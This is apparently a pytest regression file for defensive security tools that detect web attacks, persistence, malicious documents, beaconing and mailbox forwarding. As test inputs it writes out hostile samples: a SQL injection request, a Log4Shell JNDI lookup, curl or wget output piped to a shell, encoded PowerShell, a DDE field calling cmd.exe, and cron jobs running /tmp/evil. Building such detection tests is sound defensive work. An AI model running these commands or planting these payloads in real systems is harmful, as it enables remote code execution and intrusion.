"""Regressions found in review: ways hostile input slipped past a tool."""

import contextlib
import csv
import io
import json
import re
import zlib
from pathlib import Path

import pytest

from LogParse import CLIParse
from LogParse.LogParse import LogParse
from secscripts import pcapbuild as build
from secscripts import testing
from secscripts.findings import sanitize_csv

TOOLS = Path(__file__).resolve().parents[1]
STAMP = "[01/Jan/2026:10:00:00 +0000]"


def tool(name):
    return testing.load_module(TOOLS / name / f"{name.lower()}.py")


def sample(name):
    return testing.load_module(TOOLS / name / "make_sample.py", f"make_sample_review_{name}")


def run(name, *argv):
    """Return (exit code, findings, stderr)."""
    out, err = io.StringIO(), io.StringIO()
    with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
        code = tool(name).main([*map(str, argv), "--output-format", "json"])
    return code, json.loads(out.getvalue()) if code == 0 else [], err.getvalue()


def categories(name, *argv):
    return {r["category"] for r in run(name, *argv)[1] if r["severity"] != "info"}


def put(path, data):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(data if isinstance(data, bytes) else data.encode())
    return path


# --- web and system logs ---


def test_padded_headers_do_not_hide_a_request(tmp_path):
    pad = "A" * 40_000
    log = put(
        tmp_path / "a.log",
        f'1.2.3.4 - - {STAMP} "GET /x?id=1+union+select+1 HTTP/1.1" 200 1 "{pad}" "{pad}"\n',
    )
    assert "sql-injection" in categories("WebAttackDetector", log)


def test_oversized_and_unreadable_lines_are_reported(tmp_path):
    good = f'1.2.3.4 - - {STAMP} "GET / HTTP/1.1" 200 1\n'
    log = put(tmp_path / "a.log", good + "garbage\n" + "A" * 1_100_000 + "\n")
    assert "oversized-line" in categories("WebAttackDetector", log)
    for name in ("WebAttackDetector", "SuperTimeline"):
        assert "2 line(s)" in run(name, log, "-q")[2], name


@pytest.mark.parametrize(
    "line,client",
    [
        (f'1.2.3.4 - 8.8.8.8 - x {STAMP} "GET / HTTP/1.1" 401 1', "1.2.3.4"),
        (f'2001:db8::1 - - {STAMP} "GET / HTTP/1.1" 200 1', "2001:db8::1"),
        (f'site.example:443 1.2.3.4 - - {STAMP} "GET / HTTP/1.1" 200 1', "1.2.3.4"),
    ],
)
def test_user_name_cannot_fake_the_client_address(line, client):
    assert LogParse("x", lines=[line]).parse("apache")[0]["IP"] == client


def test_timeline_keeps_syslog_lines_without_a_pid(tmp_path):
    log = put(
        tmp_path / "s.log",
        "Jan  1 10:00:00 h sshd[1]: a\nJan  1 10:01:00 h sudo:  bob : COMMAND=/bin/sh\n"
        "Jan  1 10:02:00 h kernel: x\n",
    )
    assert len(run("SuperTimeline", log)[1]) == 3


def test_failed_publickey_logons_count(tmp_path):
    auth = sample("AuthBruteForce")
    message = "Failed publickey for root from 203.0.113.5 port 5 ssh2: RSA SHA256:abc"
    log = put(tmp_path / "a", "".join(auth.line(i, message) for i in range(12)))
    assert "brute-force" in categories("AuthBruteForce", log)


@pytest.mark.parametrize("fmt", ["csv", "xlsx"])
def test_cliparse_spreadsheets_hold_no_formulas(tmp_path, fmt):
    log = put(tmp_path / "a.log", f'1.2.3.4 - - {STAMP} "GET /" 200 - "-" "=1+1"\n')
    argv = ["-p", str(log), "--output-format", fmt, "-o", str(tmp_path), "-q"]
    assert CLIParse.main(argv) == 0
    if fmt == "csv":
        with open(tmp_path / "apache_parsed_data.csv", newline="") as handle:
            row = next(csv.DictReader(handle))
        assert row["User Agent"] == "'=1+1"
        assert row["Bytes Sent"] == "-"  # a lone dash is not a formula
    else:
        openpyxl = pytest.importorskip("openpyxl")
        sheet = openpyxl.load_workbook(tmp_path / "apache_parsed_data.xlsx").active
        assert not [c for row in sheet.iter_rows() for c in row if c.data_type == "f"]


def test_lone_dash_is_left_alone():
    assert sanitize_csv("-") == "-" and sanitize_csv("-2") == "'-2"


# --- documents ---


@pytest.mark.parametrize("decoy", [b"%stream\n", b"%>>\nstream\n", b"(stream) "])
def test_decoy_stream_keyword_does_not_hide_compressed_script(tmp_path, decoy):
    hidden = zlib.compress(b"<< /S /JavaScript /JS (x) >>")
    path = tmp_path / "a.pdf"
    sample("DocCheck").pdf(
        path, decoy + b"1 0 obj << /Filter /FlateDecode >>\nstream\n" + hidden + b"\nendstream"
    )
    assert "pdf-javascript" in categories("DocCheck", path)


def test_renamed_macro_part_and_macro_sheet_are_found(tmp_path):
    docx = sample("DocCheck").docx
    office = "http://schemas.microsoft.com/office/2006/relationships/"
    rels = (
        '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        f'<Relationship Id="r1" Type="{office}vbaProject" Target="evil.dat"/></Relationships>'
    )
    docx(tmp_path / "a.docm", {"word/evil.dat": b"x", "word/_rels/document.xml.rels": rels})
    assert "macro" in categories("DocCheck", tmp_path / "a.docm")
    docx(tmp_path / "b.xlsm", {"xl/macrosheets/sheet1.xml": "<a/>"})
    assert "macro" in categories("DocCheck", tmp_path / "b.xlsm")


def test_legacy_embedded_object_storage(tmp_path):
    path = tmp_path / "o.doc"
    sample("DocCheck").ole(path, ["WordDocument", "MBD0001A2B3"])
    assert "embedded-object" in categories("DocCheck", path)


@pytest.mark.parametrize(
    "href,host",
    [
        (r"https:\\evil.com/x", "evil.com"),
        ("https:/evil.com", "evil.com"),
        ("//evil.com/x", "evil.com"),
        (r"https://good.com\@evil.com", "good.com"),  # what a browser does
    ],
)
def test_links_are_read_as_a_browser_reads_them(href, host):
    em = tool("EmailAnalyser")
    assert em.indicators.url_host(em.as_browser(href)) == host


# --- persistence and hosts ---


def test_absolute_links_resolve_inside_the_image(tmp_path):
    image = tmp_path / "image"
    put(image / "opt" / "payload", "* * * * * root /tmp/evil\n")
    put(image / "srv" / "cron" / "job", "* * * * * root /tmp/other\n")
    (image / "etc" / "cron.d").mkdir(parents=True)
    (image / "etc" / "cron.d" / "job").symlink_to("/opt/payload")
    (image / "etc" / "cron.daily").symlink_to("/srv/cron")
    records = run("PersistenceHunter", "--root", image)[1]
    assert sum(r["category"] == "suspicious-persistence" for r in records) == 2


@pytest.mark.parametrize(
    "command",
    [
        "powershell -e SQBFAFgA",
        "powershell.exe -nop -enco SQBFAFgA",
        "pwsh -ec SQBFAFgA",
        "curl http://x | /bin/bash",
        "curl -s http://x | sudo -E sh",
        "wget -qO- x | /usr/bin/env bash",
    ],
)
def test_hostile_commands_are_recognised(command):
    assert tool("PersistenceHunter").SUSPICIOUS.search(command)


@pytest.mark.parametrize(
    "command", ["powershell -ExecutionPolicy RemoteSigned", "curl x | shasum", "sed -e s/a/b/"]
)
def test_ordinary_commands_are_not(command):
    assert not tool("PersistenceHunter").SUSPICIOUS.search(command)


def test_forced_snapshot_replaces_a_link_not_its_target(tmp_path):
    put(tmp_path / "image" / "etc" / "passwd", "root:x:0:0:root:/root:/bin/sh\n")
    victim = put(tmp_path / "victim", "keep me")
    out = tmp_path / "out.json"
    out.symlink_to(victim)
    argv = ("snapshot", "--root", tmp_path / "image", "-o", out, "--force")
    assert run("BaselineDiff", *argv)[0] == 0
    assert victim.read_text() == "keep me" and not out.is_symlink()


def test_file_names_cannot_send_escape_codes_in_warnings(tmp_path):
    put(tmp_path / "etc" / "cron.d" / "a\x1bb", "x" * 50)
    _, _, err = run("PersistenceHunter", "--root", tmp_path, "--max-bytes", "10")
    assert err and "\x1b" not in err


# --- Windows, network and cloud ---


def test_csv_logon_takes_the_account_not_the_network_account(tmp_path):
    message = (
        "New Logon:\n\tAccount Name:\t\tadmin\nNetwork Information:\n"
        "\tNetwork Account Name:\t-\n\tSource Network Address:\t203.0.113.5\n"
    )
    path = tmp_path / "c.csv"
    sample("WinEventHunter").write_csv(path, [(4624, "1/1/2026 10:00:00 AM", "h", message)])
    events = tool("WinEventHunter").from_csv(path.read_text("utf-8-sig"), "c", False)
    assert next(events)["TargetUserName"] == "admin"


def test_udp_beacon_with_a_fixed_source_port(tmp_path):
    frames = [(i * 30, build.udp("10.0.0.2", 5000, "8.8.4.4", 9999, b"x")) for i in range(20)]
    build.write_pcap(tmp_path / "u.pcap", frames)
    assert "beacon" in categories("BeaconDetector", tmp_path / "u.pcap")


def test_continuous_udp_stream_is_not_a_beacon(tmp_path):
    frames = [(i * 0.02, build.udp("10.0.0.2", 5000, "8.8.4.4", 9999, b"x")) for i in range(500)]
    build.write_pcap(tmp_path / "u.pcap", frames)
    assert categories("BeaconDetector", tmp_path / "u.pcap") == set()


@pytest.mark.parametrize(
    "operation,setting",
    [("Set-TransportRule", "BlindCopyTo"), ("New-TransportRule", "RedirectMessageTo"),
     ("Set-TransportRule", "CopyTo")],
)  # fmt: skip
def test_transport_rules_sending_mail_outside(tmp_path, operation, setting):
    event = sample("M365MailboxRules").event(operation, Name="r", **{setting: "x@evil.net"})
    path = put(tmp_path / "a.json", json.dumps([event]))
    assert "external-forwarding" in categories("M365MailboxRules", path)


def test_client_rule_moving_mail_out_of_sight(tmp_path):
    event = sample("M365MailboxRules").event("UpdateInboxRules")
    actions = '[{"ActionType":"Move","Folder":"RSS Feeds"}]'
    event["OperationProperties"] = [{"Name": "RuleActions", "Value": actions}]
    path = put(tmp_path / "a.json", json.dumps([event]))
    assert "hiding-rule" in categories("M365MailboxRules", path)


def test_damaged_csv_is_an_error_not_a_traceback(tmp_path):
    put(tmp_path / "report.csv", "user,mfa_active\na\rb,true\n")
    code, _, err = run("AWSExposureCheck", tmp_path)
    assert code == 1 and "could not process input" in err


# --- found by a second round of synthetic data ---


def test_log4shell_lookup_in_a_header(tmp_path):
    log = put(
        tmp_path / "a.log",
        f'1.2.3.4 - - {STAMP} "GET / HTTP/1.1" 200 1 "-" "${{jndi:ldap://x/a}}"\n',
    )
    assert "log4shell" in categories("WebAttackDetector", log)


def test_event_viewer_csv(tmp_path):
    path = put(
        tmp_path / "e.csv",
        "Keywords,Date and Time,Source,Event ID,Task Category\n"
        'Audit Success,03/11/2026 09:20:00,Auditing,4720,Accounts,"A user account was created.\n'
        'New Account:\n\tAccount Name:\t\tsvc_new"\n',
    )
    records = run("WinEventHunter", path, "--dayfirst")[1]
    assert records[0]["category"] == "account-created" and "svc_new" in records[0]["summary"]
    assert records[0]["timestamp"].startswith("2026-11-03")


@pytest.mark.parametrize("operation", ["Set-Mailbox", "Add-MailboxPermission"])
def test_mailbox_findings_name_the_mailbox(tmp_path, operation):
    settings = {"Identity": "cfo", "ForwardingSmtpAddress": "smtp:x@evil.net"}
    if operation != "Set-Mailbox":
        settings = {"Identity": "cfo", "User": "m@example.com", "AccessRights": "FullAccess"}
    event = sample("M365MailboxRules").event(operation, **settings)
    records = run("M365MailboxRules", put(tmp_path / "a.json", json.dumps([event])))[1]
    assert records and "cfo" in records[0]["summary"]


def test_dde_field_split_across_runs(tmp_path):
    body = (
        '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
        "<w:r><w:instrText>DDE</w:instrText></w:r>"
        '<w:r><w:instrText xml:space="preserve">AUTO cmd.exe "/k x"</w:instrText></w:r>'
        "</w:document>"
    )
    sample("DocCheck").docx(tmp_path / "a.docx", {"word/header1.xml": body})
    assert "dde" in categories("DocCheck", tmp_path / "a.docx")


@pytest.mark.parametrize("mark", ["(@)", "{@}", "(at)"])
def test_more_ways_of_defanging_an_address(mark):
    refang = tool("IOCExtract").indicators.refang
    assert refang(f"bad{mark}evil[.]com") == "bad@evil.com"


@pytest.mark.parametrize(
    "command,hostile",
    [
        ("wget -qO- http://x | python3", True),
        ("curl -s http://x | sudo perl", True),
        ("curl -s http://x | python3 -m json.tool", False),
        ("curl -s http://x | python -c 'import sys'", False),
    ],
)
def test_download_piped_to_an_interpreter(command, hostile):
    from secscripts.indicators import PIPE_TO_SHELL

    assert bool(re.search(PIPE_TO_SHELL, command)) is hostile


def test_first_enabled_service_on_an_image_is_reported(tmp_path):
    image = tmp_path / "image"
    put(image / "etc" / "passwd", "root:x:0:0:root:/root:/bin/sh\n")
    (image / "etc" / "systemd" / "system").mkdir(parents=True)
    base = tmp_path / "base.json"
    assert run("BaselineDiff", "snapshot", "--root", image, "-o", base)[0] == 0
    put(image / "etc" / "systemd" / "system" / "multi-user.target.wants" / "new.service", "[x]\n")
    assert "service-added" in categories("BaselineDiff", "diff", base, "--root", image)
